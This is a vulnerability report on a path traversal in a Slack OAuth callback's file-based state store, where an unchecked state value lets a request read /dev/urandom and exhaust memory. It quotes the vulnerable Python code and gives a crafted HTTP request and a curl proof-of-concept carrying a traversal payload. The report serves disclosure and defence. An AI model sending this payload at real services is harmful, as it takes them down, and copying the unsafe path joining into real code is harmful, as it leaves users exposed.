# Vulnerability Report: Path Traversal-Induced Denial of Service in OAuth Callback Handler

## Executive Summary
A critical vulnerability exists in the OAuth callback handler that allows attackers to perform path traversal attacks and cause denial of service through special device file access. The vulnerability stems from improper input validation of the `state` parameter in file operations within the `/slack/oauth_redirect` endpoint.

## Vulnerability Details

### Technical Description

The vulnerable code flow involves two components:

1. **OAuth Callback Handler** (`oauth_callback` function):
```python
@app.route("/slack/oauth_redirect", methods=["GET"])
def oauth_callback():
    if "code" in request.args:
        state = request.args["state"]  
        if state_store.consume(state): 
            code = request.args["code"]
            ......
    ......
```

2. **Vulnerable State Store** (`consume` method):
```python
def consume(self, state: str) -> bool:
    filepath = f"{self.base_dir}/{state}"  # Critical vulnerability
    try:
        with open(filepath) as f:
            created = float(f.read())
            expiration = created + self.expiration_seconds
            still_valid: bool = time.time() < expiration
```

### Attack Mechanism

1. **Initial Access**: Attacker sends crafted request to OAuth callback endpoint
2. **Path Traversal**: Malicious `state` parameter bypasses directory restrictions
3. **Special File Access**: Application accesses `/dev/urandom` or other device files
4. **Resource Exhaustion**: Infinite data stream consumption causes DoS

### Complete Attack Flow

```http
GET /slack/oauth_redirect?code=a1b2c3&state=../../../../../../dev/urandom HTTP/1.1
Host: vulnerable-app.com
```

**Request Processing:**
1. Flask routes request to `oauth_callback()`
2. `state` parameter extracted directly from request args
3. `state_store.consume("../../../../../../dev/urandom")` called
4. File path becomes `/app/states/../../../../../../dev/urandom` → `/dev/urandom`
5. `open("/dev/urandom")` succeeds, file reading begins
6. `f.read()` attempts to read infinite random data stream
7. Memory exhaustion or timeout occurs

## Proof of Concept

```bash
# Single request consuming significant memory
curl "http://localhost:5000/slack/oauth_redirect?code=test&state=../../../../../../dev/urandom"
```
